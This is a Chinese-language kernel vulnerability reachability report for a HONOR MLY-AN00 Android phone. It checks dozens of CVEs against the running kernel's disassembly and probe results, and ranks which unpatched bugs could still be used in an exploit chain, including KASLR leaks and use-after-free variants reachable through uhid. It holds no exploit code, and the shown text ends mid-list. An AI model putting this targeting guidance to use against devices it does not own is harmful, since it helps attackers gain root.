# CVE 可达性分析报告（本机）

> 本文引用的 Linux 内核源码片段为 **GPL-2.0-only**，不属于本仓库的 MIT
> 许可；许可文本见 `LICENSES/GPL-2.0-only.txt`，说明见
> `THIRD-PARTY-NOTICES.md`。

> **历史记录（保留供追溯）**：本文写于净室链完成前，其中 56661 利用
> 阶段、keeper、su 就绪、6.12 profile 等结论已被后续实测取代。现行规则
> 以 `README.md`、`KSU-CHAIN.md`、`CHAIN-PRINCIPLES.md` 为准。

日期：2026-11-22  
对象：HONOR MLY-AN00（Magic9），Android 17 / SDK 37  
目的：核对 ChatGPT 对话中列出的 CVE，在本机上做**补丁状态**与**攻击面可达性**验证。没有触发任何漏洞利用，未造成崩溃；诊断用的 `kptr_restrict` 与 tracefs 设置已恢复。

## 1. 本机基线

| 项目 | 值 |
|---|---|
| 构建 | `HONOR/MLY-AN00/HNMLY:17/HONORMLY-AN00/11DLDLD117SP5C00E117:user/release-keys` |
| 安全补丁级别 | **2026-10-01**（system 与 vendor 相同） |
| 内核 | `6.12.58-android16-6-g142ddad31e60-abogki576095858-4k` |
| 内核构建时间 | 2026-10-22 15:45:20 UTC（clang 19.0.1，LTO/CFI/shadow-call-stack） |
| 页大小 | 4 KB；`/sys/kernel/mm/pgsize_migration/enabled = 1` |
| 进程上下文 | `uid=10301`，`u:r:untrusted_app_27:s0`，Seccomp=2，无 capability |
| shell 上下文 | `uid=2000`，`u:r:shell:s0`，Seccomp=0 |
| 现有 root | KernelSU 3.0.0-r1，`su` 可用（`u:r:ksu:s0`） |

关键内核配置：

- `CONFIG_USER_NS` **未开启**
- `CONFIG_ENCRYPTED_KEYS` **未开启**（`CONFIG_KEYS=y`）
- `CONFIG_IP_SCTP` **未开启**
- `CONFIG_DRM_MSM` **未开启**（厂商 `msm_drm.ko` 是显示驱动；GPU 是 `msm_kgsl`）
- `CONFIG_ARM64_4K_PAGES=y`，16K 页迁移代码在运行
- `CONFIG_KVM=y`、`CONFIG_PKVM_PVIOMMU=y`、`CONFIG_VFIO_PKVM_IOMMU=y`，但 `/dev/kvm` 不存在
- `CONFIG_FUSE_FS=y`、`CONFIG_IO_URING=y`、`CONFIG_KPROBES=y`
- `CONFIG_KALLSYMS_ALL=y`（符号名可读，地址受 `kptr_restrict=2` 保护）

## 2. 方法

1. 用 cve.org CNA 记录核对对话中的 31 个 CVE，确认编号、描述、修复版本与参考提交。
2. 从本机 `boot_a`（`/dev/block/by-name/boot_a` → `sde27`）取出**运行中的内核镜像**（未压缩 arm64 Image，41,441,792 字节），用 `vmlinux-to-elf` 重建带 129,139 个符号的 ELF（`<workspace>/kernel.elf`），对关键函数做反汇编比对。
3. 在 `untrusted_app` 与 `shell` 两个上下文运行系统调用/设备节点探针（`<workspace>/reach/reach.c`、`diag.c`），记录 errno。
4. 用 tracefs kprobe 验证 FUSE、mmap 等实际代码路径是否被走到；测试后已关闭 tracing 并删除 kprobe。

> 说明：补丁判断基于**运行中的 boot 镜像**，比只看 SPL 可靠；但厂商内核可能还有源码级差异，结论以反汇编证据为准。

## 3. 结论总表

| CVE | 本机补丁状态 | 从 App 可达 | 从 shell 可达 | 判断 |
|---|---|---|---|---|
| **CVE-2026-98260** | **未打**（`begin_new_exec` 仍是旧顺序） | 是（timer + 非 leader exec） | 是 | **你们已实现** |
| **CVE-2026-64560** | 你们已实现 | 是 | 是 | **你们已实现** |
| **CVE-2026-99491** | **未打**（修复在 6.12.117，构建早于该版本） | 否（`/dev/uhid` 拒绝） | 是（shell 在 uhid 组） | **你们已成功** |
| **CVE-2026-64563** | **未打**（`iter->p` 未清零） | 否（SOCK_DIAG/TIPC/proc 均被拒） | **是**（`/proc/net/netlink` 可读，NETLINK_ROUTE 可建） | 唯一“未打且非 App 不可达”的候选，shell 侧可利用 |
| CVE-2026-58825 | 已打（`put_dmabuf_info` 已调用） | 是（`unshare(CLONE_FILES)` + dma-buf） | 是 | 不可用 |
| CVE-2026-58826 | 已打（同上） | 是 | 是 | 不可用 |
| CVE-2026-58942 | 已打（`do_fault_around` 有 `vma_off >= nr_data_pages` 早退） | 是（mmap/页故障） | 是 | 不可用 |
| CVE-2026-58845 | 已打（`vma_pad_pages` 有 WARN/钳制；修复字符串在镜像中） | 是 | 是 | 不可用 |
| CVE-2026-58829 | **未打**（`fuse_backing_mmap` 仍是旧代码） | 否（legacy backing 未被使用） | 否（`/dev/fuse` 0600 root） | 代码在，路径死 |
| CVE-2026-58827 | 已打（`copy_dmabuf_info` 改为从 files/VMA 重算） | 是（dma-buf + fork） | 是 | 不可用（且是竞态） |
| CVE-2026-58824/44/47 | 未逐一反汇编 | 否（无 `/dev/kvm`；`/dev/vfio` 拒绝） | 否 | pKVM/VFIO，不可达 |
| CVE-2026-58846/48/58941 | 9 月公告，SPL 10-01 覆盖 | 否/特殊 | 否 | 不可达 |
| CVE-2026-98222 | 未打（6.12.112） | **否**（`CONFIG_ENCRYPTED_KEYS=n`，`add_key` 被 seccomp 拦截） | 否（SELinux 拒绝 add_key） | 不可达 |
| CVE-2026-98180 | 未打（6.12.117） | **否**（无 `CONFIG_DRM_MSM`；`/dev/dri` 拒绝） | 否 | 驱动不存在 |
| CVE-2026-99284/43284 | 未打（6.12.117） | **否**（`CONFIG_USER_NS=n`，XFRM netlink 拒绝） | 否 | 不可达 |
| CVE-2026-74469 | 未打（6.12.103） | **否**（`CONFIG_IP_SCTP=n`） | 否 | 不可达 |
| CVE-2026-80844 | 未打（6.12.108） | **否**（XFRM netlink 拒绝） | 否 | 不可达 |
| CVE-2026-81000 | 未打（6.12.109） | **否**（`/dev/net/tun` 拒绝） | 否 | 不可达 |
| CVE-2026-31629 | 已打（6.12.83，SPL 覆盖） | 否（需 NFC 近场） | 否 | 不可用 |
| CVE-2026-98256/89754/80775/97941/98385/98776 | 不适用 | — | — | 漏洞代码在 6.15/6.17/6.18/6.19/7.x 才引入，6.12.58 没有 |
| ZDI-CAN-33367 | 不适用 | 否（userns/XFRM） | 否 | 不可达 |

## 4. 关键二进制证据

### 4.1 CVE-2026-98260：未打

`begin_new_exec`（`0xffffffc0806c8c58`）调用顺序：

```
0xffffffc0806c90b4  bl set_mm_exe_file
0xffffffc0806c94d4  bl posix_cpu_timers_exit
0xffffffc0806c94e4  bl exit_itimers
0xffffffc0806c94e8  bl flush_itimer_signals
```

修复版（6.12.112）应在 `set_mm_exe_file` **之前**调用 `posixtimer_exec()`。本机仍是“晚清理”的旧顺序，故未打；与你们已实现的事实一致。

### 4.2 CVE-2026-64563：未打

`rhashtable_walk_start_check`（`0xffffffc08097bfc8`）在 `iter->walker.tbl == NULL` 的重启分支：

```
0xffffffc08097c0b4  ldr  x8, [x21]          ; ht->tbl
0xffffffc08097c0b8  mov  w0, #-11           ; -EAGAIN
0xffffffc08097c0bc  stp  x8, xzr, [x19,#0x28] ; tbl, slot/skip = 0
```

没有向 `iter->p`（`[x19,#0x8]`）写 0。修复提交 `ba510b5e…` 只加了一行 `iter->p = NULL;`，本机缺这一行，判定未打。

触发面实测：

- `socket(AF_NETLINK, SOCK_RAW, NETLINK_SOCK_DIAG)`：App **EACCES**，shell **EACCES**，root 可。
- `socket(AF_TIPC)`：App/shell **EACCES**，root 可。
- `/proc/net/netlink`：App **EACCES**，shell **可读**。
- `NETLINK_ROUTE` socket：App **可建**（shell 也可）。

因此对话里 Microsoft 报告的 `netlink_diag` 路径在本机对 App 和 shell 都被 SELinux 挡住；但 **shell 可通过 `/proc/net/netlink` 的 `netlink_seq_start/next` 触发同一个 rhashtable walk**（该函数在 vmlinux 里确实调用 `rhashtable_walk_start_check`）。这是本机目前唯一“补丁未打、且有非 root 上下文可触达入口”的项目，但它需要表扩容与 seq_file 分段读取的配合，属于并发状态协调型；从 `untrusted_app` 直接打不行。

### 4.3 CVE-2026-58942 / 58845：已打

`do_pte_missing` 内联的 `do_fault_around`（`0xffffffc0800fd8ec`）：

```
bl   vma_data_pages
cmp  x20, x0            ; vma_off vs nr_data_pages
b.hs 0xffffffc0800fd47c ; >= 则早退，跳过 fault-around
```

这正是修复版的提前返回。`vma_pad_pages`（`0xffffffc080287810`）也有 `cmp nr_pad, nr_pages; b.hi WARN; brk` 钳制，且镜像中含修复新增字符串 `Invalid attempt to madvise padding on MAP_SHARED vma`、`Unable to parse filepath`。两者均判定已打。

### 4.4 CVE-2026-58825 / 58826：已打

`ksys_unshare` 与 `unshare_files` 中都出现对 `put_dmabuf_info` 的调用：

```
ksys_unshare+0x25c   bl put_dmabuf_info
unshare_files+0x68   bl put_dmabuf_info
```

并存在 `dma_buf_begin_new_exec`、`copy_dmabuf_info`。这正是 2025-12 至 2026-04 的 dmabuf 记账修复系列。接口本身可达（`unshare(CLONE_FILES)` 成功，`/dev/dma_heap/system` 可分配 4K dma-buf），但补丁已在。

### 4.5 CVE-2026-58829：代码未打，但路径不可达

`fuse_backing_mmap`（`0xffffffc080806970`）仍是旧代码：

```
0xffffffc0808069d0  str  x20, [x1,#0x58]   ; vma->vm_file = backing_file
...
0xffffffc080806a04  csel x0, x19, x20, eq  ; ret==0 ? file : backing_file
0xffffffc080806a08  bl   fput
```

修复版应调用 `vma_set_file()` 并在 `call_mmap` 失败时直接返回；本机没有。但实际路径未被走到：

- `/dev/fuse` 权限 `0600 root:root`，App 直接打开 **EACCES**。
- kprobe `fuse_backing_open`、`fuse_backing_mmap`、`fuse_passthrough_mmap` 在 App 对 `/sdcard/Download`、`Pictures`、`DCIM`、`Android/media` 的文件做 open/write/mmap 时**全部 0 次命中**。
- 也就是说，Android 17 的 MediaProvider 没有对普通 App 文件启用 legacy `backing_file`（也没有启用新的 passthrough mmap），走的是普通 FUSE mmap。
- 进一步检查本机 MediaProvider（`/apex/com.android.mediaprovider/.../MediaProvider.apk`）的 `libfuse_jni.so`：其中使用的是新接口 `fuse_passthrough_open` / `fuse_passthrough_enable` / `fuse_passthrough_close`，并读取 `/sys/fs/fuse/features/fuse_passthrough`；没有 legacy `fuse_backing_open` 的调用。故这条 legacy 路径在本机系统组件中没有使用者。

结论：内核代码层面确实未打，但本机没有可达的调用者；只有让某个特权 FUSE daemon 使用 legacy `FUSE_DEV_IOC_BACKING_OPEN` 才可能触达。

### 4.6 不可达的几类

- **CVE-2026-98222**：`CONFIG_ENCRYPTED_KEYS` 未编入；`add_key`/`request_key` 在 App 侧返回 ENOSYS（seccomp），shell 侧返回 EACCES（SELinux）。双重不可达。
- **CVE-2026-98180**：`CONFIG_DRM_MSM` 未编入；厂商 `msm_drm.ko` 只含显示驱动符号（`msm_drm_*`、`msm_gem_vma.c`），没有 `msm_ringbuffer_destroy`/`msm_gem_vm`/`drm_gpu_scheduler`；GPU 是 `msm_kgsl`。`/dev/dri/*` 对 App 也是 EACCES。
- **CVE-2026-99284 / 43284 / ZDI-CAN-33367**：`CONFIG_USER_NS` 未开启；`NETLINK_XFRM`、`NETLINK_NETFILTER`、`NETLINK_GENERIC` 均 EACCES。
- **CVE-2026-74469**：`CONFIG_IP_SCTP` 未开启。
- **CVE-2026-81000**：`/dev/net/tun` EACCES。
- **pKVM/VFIO 系列**：`/dev/kvm` 不存在，`/dev/vfio/vfio` EACCES；App 无入口。
- **NFC CVE-2026-31629**：修复在 6.12.83，SPL 10-01 已覆盖；且触发需要 NFC 近场，不是本机 App 可本地触发。

## 5. App / shell 攻击面实测

App（`untrusted_app_27`）侧：

| 接口 | 结果 |
|---|---|
| `unshare(CLONE_NEWUSER)` | EINVAL（`USER_NS=n`） |
| `unshare(CLONE_NEWNET)` | EPERM |
| `unshare(CLONE_FILES)` | **成功** |
| `add_key` / `request_key` | ENOSYS（seccomp） |
| `perf_event_open` / `bpf` | EACCES（SELinux；`perf_event_paranoid=-1` 但被策略挡住） |
| `io_uring_setup` | ENOSYS（seccomp） |
| `userfaultfd` | EPERM |
| `socket(AF_INET, SCTP)` | EACCES（且 `IP_SCTP=n`） |
| `NETLINK_ROUTE` | **成功** |
| `NETLINK_XFRM / NETFILTER / GENERIC / UEVENT / SOCK_DIAG` | EACCES |
| `AF_PACKET` / `AF_VSOCK` / `AF_TIPC` | EACCES |
| `/dev/binder`、`/dev/ashmem`、`/dev/kgsl-3d0` | 可打开 |
| `/dev/dma_heap/system`（只读）+ `DMA_HEAP_IOCTL_ALLOC` | **可分配** |
| `/dev/dri/renderD128`、`/dev/sw_sync`、`/dev/fuse`、`/dev/net/tun`、`/dev/uhid`、`/dev/vhost-vsock`、`/dev/vfio/vfio` | EACCES |
| `/dev/kvm` | 不存在 |
| `/proc/net/netlink` | EACCES |

shell（`u:r:shell:s0`）侧差异：

- `/dev/uhid` **可打开**（shell 在 `uhid` 组）——这与 CVE-2026-99491 的 HID 路径一致。
- `/proc/net/netlink` **可读**；`NETLINK_ROUTE` 可建。
- `/dev/ashmem`、`/dev/dri/*`、`/dev/fuse`、`/dev/vfio/*`、`/dev/kvm` 仍不可用。
- `NETLINK_SOCK_DIAG`、`TIPC`、`add_key`、`perf_event_open`、`bpf` 仍 EACCES。

## 6. 总判断

1. **对话中的 11 月 Android 内核批次（58825/58826/58845/58942/58827）在本机均已打补丁**，虽然 SPL 还是 2026-10-01；厂商的 ACK 合并早于公告。不要再用 SPL 推断这批漏洞。
2. **CVE-2026-58829 是唯一“代码未打”的 11 月批次项**，但 legacy FUSE backing 在本机没有使用者，普通 App 和 shell 都走不到；除非能让特权 FUSE daemon 启用 legacy backing，否则不可利用。
3. **CVE-2026-64563 未打**，但 `netlink_diag` 和 TIPC 入口对 App/shell 都被 SELinux 挡住；只有 shell 读 `/proc/net/netlink` 这条 `netlink_seq_*` 路径可用。若你们有 shell 侧的执行条件，这是剩余列表里唯一值得继续看的项目；纯 App → root 不成立。
4. 其余：98222 缺配置、98180 缺驱动、99284/43284 缺 userns/XFRM、74469 缺 SCTP、81000 缺 tun、pKVM 缺 `/dev/kvm`、98256/89754/80775/97941/98385/98776 的代码在 6.12 里根本不存在。
5. **除你们已实现的 98260/64560/99491 外，这份对话清单里没有新的“App 可达 + 未打补丁”CVE。** 下一步要么转向 shell 侧的 64563，要么跳到清单之外的新漏洞；继续在这 31 个编号里找，产出会很有限。

## 7. 备注

- 设备已装 KernelSU（`su` 可用），所以“拿 root”本身不是本机的能力边界；上述判断针对的是**普通 App / shell 上下文能否触发内核漏洞**。
- 所有测试均为无害探针：只做 socket/open/ioctl 分配 4 KB dma-buf/mmap 读一页，没有触发任何 UAF，也没有构造竞态。
- 诊断期间临时把 `kptr_restrict` 置 0 读取符号地址，随后已恢复为 2；tracefs `tracing_on=0`，kprobe 已清空。
- 重建的带符号内核：`<workspace>/kernel.elf`；探针源码：`<workspace>/reach/reach.c`、`diag.c`。

## 8. 第二批更新（2026-11-22，新增对话与 98937）

用户补充了更新后的对话，并说明 **CVE-2026-98937 已成功实现**，因此 98937 不再作为候选评估。新增/新评估的编号如下。

### 8.1 新表

| CVE | 修复版本/时间 | 本机补丁 | App 可达 | shell 可达 | 判断 |
|---|---|---|---|---|---|
| **CVE-2026-98432** | 6.12.113，2026-10-15 | **未打**（两个析构函数仍用 `kfree`） | **是**（TCP + `IP_OPTIONS` 可设） | 是 | **新增：唯一“未打 + App 有入口”的候选，但是竞态，KASLR 泄露有争议** |
| **CVE-2026-99223** | 6.12.115，2026-10-30 | **未打**（修复晚于本机 10-22 构建） | **否**（key syscall 全部 ENOSYS） | **否**（`add_key` EACCES） | KASLR 辅助，本机不可用 |
| **CVE-2026-98937** | 6.12.113，2026-10-15 | 未单独核验 | **否**（`perf_event_open` EACCES） | **否**（EACCES） | 你们已实现；本机当前上下文打不了，见 8.3 |
| CVE-2026-80604 | 6.12.97，2026-07-24 | **已打**（`__hid_report_raw_event` 在 `data[0]` 前检查 size） | 否（`/dev/uhid` 拒绝） | 是（uhid 可开） | HID OOB read；已打 |
| CVE-2026-58828 | ACK 2026-04-22 | **已打**（`get_dmabuf_info` 符号存在） | 是（dma-buf + fork） | 是 | 竞态；已打 |
| CVE-2026-53256 | 6.12.94，2026-06-19 | 未核验（模块在 vendor_boot） | **否**（RFCOMM socket EACCES） | **否**（EACCES；root 才可） | 蓝牙 RFCOMM 竞态；非 App/shell 入口 |
| CVE-2026-59043/44/45 | 2026-11 公告 | 未核验 | **否**（无 `/dev/kvm`） | 否 | pKVM/IOMMU，无入口 |
| CVE-2026-99238 | 6.15+ 才受影响 | 不适用 | — | — | 6.12.58 没有对应代码 |
| CVE-2026-80724 | 6.13+ 才受影响 | 不适用 | — | — | `CONFIG_PTP_1588_CLOCK_VMCLOCK` 未设 |
| ZDI-26-999 | 修复提交 `4fb97547…` | 不适用 | 否 | 否 | `CONFIG_HUGETLBFS` 未设，无 hugetlb |

### 8.2 关键证据

**CVE-2026-98432 未打：**

`inet_sock_destruct`（`0xffffffc0802d9544`）在释放 `inet->inet_opt` 处仍是：

```
0xffffffc0802d95d8  bl kfree
```

`tcp_v4_reqsk_destructor`（`0xffffffc081113cf8`）也是：

```
0xffffffc081113d08  bl kfree
```

修复版应改为 `kfree_rcu(..., rcu)`（调用 `kvfree_call_rcu` 或等价 RCU 延迟释放）。本机两处都是直接 `kfree`，判定未打。触发面：普通 App 可以建 TCP socket，`setsockopt(IPPROTO_IP, IP_OPTIONS, …)` 实测成功（NOP 选项 4 字节），因此漏洞所需的对象和路径存在；难点是 SYN 重传与子 socket 生命周期的竞态窗口。另外，`CONFIG_MPTCP` **未开启**，公开报道中那条“MPTCP 场景下推导 KASLR slide”的链在本机不成立；普通 TCP 的 UAF 仍在，但只是竞态原语，不是现成的地址泄露。

**CVE-2026-99223 不可达：**

- App：`keyctl`（GET_KEYRING_ID / JOIN / DESCRIBE）、`add_key`、`request_key` 全部 **ENOSYS**（seccomp）。
- shell：`keyctl(JOIN_SESSION_KEYRING)` 可成功，但 `add_key`、`keyctl(DESCRIBE)`、`keyctl(GET_KEYRING_ID)` 均 **EACCES**；`/proc/keys`、`/proc/key-users` 也 EACCES。
- 该 KASLR oracle 需要用户插入已知描述的 Key 并观察 `KEYCTL_READ` 顺序；没有 `add_key` 就构造不出来。按版本时间线推断未打（6.12.115 发布于 2026-10-30，晚于本机 10-22 构建；未做二进制确认），但入口被沙箱封死，补丁状态不影响结论。

**CVE-2026-98937 在本机的上下文限制：**

- `perf_event_open` 在 `untrusted_app_27` 与 `shell` 下都返回 **EACCES**（SELinux；`perf_event_paranoid=-1` 不生效）。
- 因此即使本机内核未打该权限检查修复，当前这两个非 root 上下文也无法使用这个 perf callchain oracle。若你们的 98937 实现是在 HONOR YLP-W00 / Redmi K70 或别的 SELinux 域完成的，这与本机结论不冲突；要迁到 MLY-AN00，需要先解决 perf 的 SELinux 入口。

**CVE-2026-80604 已打：**

`__hid_report_raw_event`（`0xffffffc080e90d10`）在读取 `data[0]` 前有：

```
cbz x3, error     ; data == NULL
cbz w4, error     ; size == 0
ldrb w10, [x2]    ; data[0]
```

这正是“先校验 numbered report 的 size，再取 report ID”的修复顺序。

**CVE-2026-58828 已打：**

`get_dmabuf_info` 符号存在（`0xffffffc080be8b08`），修复提交 `b597ddd5`/`0285abdf`（2026-04-22）引入的 `task_lock` + 引用计数逻辑已在。

### 8.3 更新后的总判断

1. **98937 已实现，排除。** 本机 perf 入口被 SELinux 拒绝，若要在 MLY-AN00 上复现，需要另找能通过 `perf_event_open` 的域或先绕过该策略；这与“漏洞本身是否已修”是两个问题。
2. **99223 是“未打但不可达”**：Keyring 接口在 App 和 shell 都被封死，`/proc/keys` 也不可读。它不能作为本机的 KASLR 辅助。
3. **98432 是第二批里唯一“未打 + App 有入口”的项目**，但它是 TCP 竞态，且公开资料对 KASLR 泄露是否稳定存在分歧。它更像 99491 那样的“可控性待验证的竞态”，不是 98937 那种已确认的 oracle。
4. **80604、58828 已打**；53256 对 App/shell 都没有 RFCOMM 入口；59043/44/45 无 `/dev/kvm`；99238/80724 的代码不在 6.12；ZDI-26-999 的 hugetlb 未编译。
5. 如果目标是给 98937 之后找新的 KASLR 辅助：**99223 在本机不可用，98432 是唯一还能在 App 上下文碰到的新对象**，但需要先解决竞态和泄露稳定性；否则这份更新里没有比 98937 更直接的新 oracle。

## 9. 第三批更新（2026-11-22，最近两周 + 99491 原始链）

第三份对话把范围收紧到 2026-11-08 至 11-22，并沿着 CVE-2026-99491 的原始 PoC 记录追到了它的配套 KASLR 泄露 **CVE-2026-98499**，以及同批 Wacom、OverlayFS、assoc_array、Ceph 等项目。非 CVE 的 ZDI-26-999 / ZDI-CAN-33264 也一并核对。

### 9.1 新表

| CVE / 编号 | 修复版本/时间 | 本机补丁 | App 可达 | shell 可达 | 判断 |
|---|---|---|---|---|---|
| **CVE-2026-98499** | 6.12.112，2026-10-03 | **未打**（二进制仍是 `maxusage` 循环） | 否（`/dev/uhid` 拒绝） | **是**（uhid 可开 + Wacom 驱动内置） | **99491 原始链的 KASLR 泄露；本机可用，优先级最高** |
| **CVE-2026-99489** | 6.12.117，2026-11-10 | 按同批推断未打 | 否（uhid） | **是** | Wacom sibling 生命周期 UAF，99491 的根因重设计 |
| **CVE-2026-99490** | 6.12.117，2026-11-10 | 按同批推断未打 | 否（uhid） | **是** | Wacom Bamboo pad UAF，同一入口的另一种触发 |
| **CVE-2026-99477** | 6.12.117，2026-11-10 | 未打/未核验 | **否**（PAGEMAP_SCAN ioctl EACCES） | **否**（EACCES） | 与 ZDI-26-999 同一个 bug；入口被 SELinux 封死 |
| ZDI-26-999 / ZDI-CAN-33264 | 修复提交 `4fb97547…` | 同上 | 否 | 否 | 与 99477 是同一提交，不是独立漏洞 |
| CVE-2026-99417/99419/99424 | 6.12.117，2026-11-10 | 未打 | 否 | 否 | OverlayFS；本机只有只读 system overlay，无 userns/挂载能力 |
| CVE-2026-99566/99567 | 6.12.118，2026-11-20 后 | 未打 | 否 | 否 | assoc_array；主要 `BUG_ON`/DoS，且 keyring 接口被封 |
| CVE-2026-99304/99306 | 6.12.117 等 | 不适用 | 否 | 否 | `CONFIG_CEPH_FS` 未开启 |
| CVE-2026-59609 | Pixel 2026-11 公告 | 不适用 | 否 | 否 | PowerVR fence manager；本机是 Adreno，`CONFIG_DRM_POWERVR` 未设 |
| CVE-2026-58801 | Pixel 2026-11 公告 | 不适用 | 否 | 否 | arm-smmu-v3；`CONFIG_ARM_SMMU_V3` 未设，且需 System 权限 |
| CVE-2026-59618 | Pixel 2026-11 公告 | 不适用 | 否 | 否 | smfc V4L2；`CONFIG_VIDEO_SMFC` 未设 |

### 9.2 关键证据

**CVE-2026-98499 未打且正是 99491 链里的泄露：**

`wacom_wac_report`（`0xffffffc080ed7670`）中，内联的 serial enforce 循环仍是：

```
0xffffffc080ed7a48  ldr w20, [x27, #0x18]   ; field->maxusage
0xffffffc080ed7a68  ldr w20, [x27, #0x18]
0xffffffc080ed7a6c  add w28, w28, #1
0xffffffc080ed7a70  cmp w28, w20
```

修复版把上界改成 `field->report_count`（结构体偏移 `0x28`），本机仍是 `maxusage`（`0x18`），判定未打。该函数通过 HID 描述符里“usage 数大于 Report Count”触发越界读，读到的值进入 `wacom_wac->serial[0]` 并以 `MSC_SERIAL` 事件送到用户态——这正是对话里说的 99491 配套 KASLR 泄露。入口与 99491 相同：App 打不开 `/dev/uhid`，但 **shell 可以**；Wacom 驱动 `CONFIG_HID_WACOM=y` 内置。你们既然已有 99491 成功实现，这条泄露路径应当是同一套 uhid/HID 环境，可直接复用。

**CVE-2026-99489/99490：**

- 修复提交日期 2026-09-09，稳定分支 6.12.117（11-10）；本机 10-22 构建。
- 99489 的修复新增 `wacom_compare_device_paths()` 并重设计 `wacom_hdev_data`；本机 kallsyms 中没有该符号（可能内联，但结合 98499 未打，整批 Wacom 修复大概率未合并）。
- 99490 用 RCU 保护 `wacom_shared->pen/touch`；本机仍是旧的直接指针访问。
- 两者都可从 shell 的 uhid 入口构造 sibling 设备/断开事件触发，是 99491 之外的备选 UAF。

**CVE-2026-99477 与 ZDI-26-999 是同一个 bug：**

ZDI 公告给出的修复提交 `4fb975471717c953f912776bb60301add1ffae11` 就是 `fs/proc/task_mmu: pin mm_users in do_pagemap_scan()`；CVE-2026-99477 的引用列表里也包含同一提交。因此不是两个独立漏洞。

本机实测：

- `open("/proc/self/pagemap")` 和 `open("/proc/<child>/pagemap")` 都成功；
- 但 `ioctl(fd, PAGEMAP_SCAN, …)` 在 App 和 shell 都返回 **EACCES**，只有 root 成功；
- 另外 `CONFIG_HUGETLBFS` 未开启，`/proc/sys/vm/nr_hugepages` 不存在，CVE 描述里的 hugetlb VMA 路径本身也不成立。

所以 99477/ZDI-26-999 在本机不可达，补丁状态不影响结论。

**OverlayFS（99417/99419/99424）：**

`CONFIG_OVERLAY_FS=y`，但本机的 overlay 都是只读 system/product 分区（`ro,lowerdir=…`），没有可供普通 App 写入的 upperdir；`CONFIG_USER_NS` 未开启，App 也没有 `CAP_SYS_ADMIN`，不能自己 mount overlay。三个 bug 都需要在可写 overlay 上做 copy-up/rename/unlink，因此不可达。

**assoc_array（99566/99567）：**

`CONFIG_KEYS=y` 但 keyctl/add_key 在 App 是 ENOSYS、shell 是 EACCES；`/proc/keys` 也拒绝。assoc_array 在 Android 上主要服务于 keyring，且这两个问题主要是分配失败/异常树形导致的 `BUG_ON`，没有 LPE 原语。不可达，也不值得投入。

**Ceph / PowerVR / Pixel 专属：**

- `CONFIG_CEPH_FS`、`CONFIG_CEPH_LIB` 未开启；Ceph 客户端不存在。
- 本机 GPU 是 Adreno（`msm_kgsl`），`CONFIG_DRM_POWERVR` 未开启；59609 的 PowerVR fence manager 不存在。
- `CONFIG_ARM_SMMU_V3` 未开启；58801 不适用。
- `CONFIG_VIDEO_SMFC` 未开启；59618 不适用。

### 9.3 非 CVE 方向

- **ZDI-26-999 / ZDI-CAN-33264**：已核对，与 99477 同一提交，入口被 SELinux 拒绝；不是独立候选。
- **厂商驱动**：本机 App 真正能打开的厂商节点很少。实测 `/dev/kgsl-3d0`（0666，`gpu_device`）可读写，是最大的一块非 CVE 攻击面；`/dev/hwbinder`、`/dev/binder`、`/dev/ashmem`、`/dev/dma_heap/system`（只读 + ALLOC）也可用。`/dev/udmabuf`、`/dev/vndbinder`、`/dev/synx_device`、`/dev/fastrpc-*`、`/dev/media*`、`/dev/video*` 对 App 都是 EACCES。
- 如果要做非 CVE 审计，优先 `msm_kgsl`（GPU ioctl 面）和 `dma-buf` heap；`synx`/`fastrpc`/camera 需要先解决 SELinux 或走对应系统服务，不是纯 App 入口。

### 9.4 第三批结论

1. **最有价值的新发现是 98499**：它就是 99491 原始链的 KASLR 泄露，本机未打且与 99491 共用 uhid/Wacom 入口。你们已经打通 99491，这条泄露应当可以直接复用；如果现有 payload 用的是 98937，那么在 MLY-AN00 上 98499 比 98937 更现实（98937 的 perf 入口在本机被 SELinux 拒绝）。
2. **99489/99490 是同一 Wacom 家族的备选 UAF**，入口相同，按同批推断未打；适合作为 99491 的备选或补充原语。
3. **99477/ZDI-26-999 不可达**：PAGEMAP_SCAN ioctl 被 SELinux 拒绝，且 hugetlb 未编译；不是本机候选。
4. OverlayFS、assoc_array、Ceph、PowerVR、Pixel SMMU/smfc 均因配置、驱动或权限不可达。
5. 非 CVE 方向，`msm_kgsl` 是唯一大面积 App 可达的厂商驱动；其余 vendor 节点基本被 SELinux/DAC 挡住。

## 10. 第四批更新（2026-11-22，98499 已实现）

用户确认 **CVE-2026-98499 已实现**，因此它不再是待评估项。第四份对话补充了 OverlayFS 信息泄露、Panthor、taprio、hugetlb、ksmbd、BPF local storage，以及“CVE-2026-99567 有公开 root PoC”的修正。

### 10.1 新表

| CVE / 编号 | 修复版本/时间 | 本机补丁 | App | shell | 判断 |
|---|---|---|---|---|---|
| **CVE-2026-99567** | 6.12.118，2026-11-20 后 | **未打** | **否**（keyctl/add_key ENOSYS） | **否**（add_key EACCES） | 有公开 root PoC，但 assoc_array 在本机只被 keyring 使用，入口被封 |
| CVE-2026-99418 | 6.12.117，2026-11-10 | 未打 | 否 | 否 | OverlayFS + FUSE lower 的 xattr 内核指针泄露；本机无可用可写 overlay |
| CVE-2026-99420 | 6.12.117，2026-11-10 | 未打 | 否 | 否 | 需要 userns 挂载 volatile overlay；`CONFIG_USER_NS=n` |
| CVE-2026-99480 | 6.12.117 等 | 不适用 | 否 | 否 | Panthor DRM；`CONFIG_DRM_PANTHOR` 未设，本机 Adreno |
| CVE-2026-98797 | 待核 | 不适用 | 否 | 否 | taprio qdisc；`CONFIG_NET_SCH_TAPRIO` 未设，且需 CAP_NET_ADMIN |
| CVE-2026-99506 | 6.12.118 等 | 不适用 | 否 | 否 | hugetlb folio UAF；`CONFIG_HUGETLBFS` 未设 |
| ZDI-CAN-33360 | 无 CVE | 未核验 | 否 | 否 | BPF Local Storage 竞态 UAF；`bpf()` 在本机 EACCES |
| CVE-2026-99534 | 待核 | 不适用 | 否 | 否 | ksmbd；`CONFIG_SMB_SERVER` 未设 |
| **CVE-2026-99489/99490** | 6.12.117，2026-11-10 | 按同批推断未打 | 否（uhid） | **是** | 98499 已实现后，仍是同一 Wacom 入口的剩余 UAF 变体 |
| CVE-2026-98499 | 6.12.112 | 未打 | 否（uhid） | 是 | **已实现，排除** |
| CVE-2026-99491 | 6.12.117 | 未打 | 否（uhid） | 是 | **已实现，排除** |

### 10.2 关键证据

**CVE-2026-99567 的公开 root PoC 在本机不可用：**

对运行内核做 BL 扫描，`assoc_array_insert` / `delete` / `gc` / `find` / `iterate` 的全部调用点都在 keyring 代码里：

```
__key_link_begin, key_link, key_move, key_unlink,
keyring_gc, search_nested_keyrings, find_key_to_update, keyring_read
```

没有 RxRPC 或其他用户（`CONFIG_AF_RXRPC` 未开启）。而这些 keyring 接口在本机：

- App：`keyctl` / `add_key` / `request_key` 全部 **ENOSYS**（seccomp）
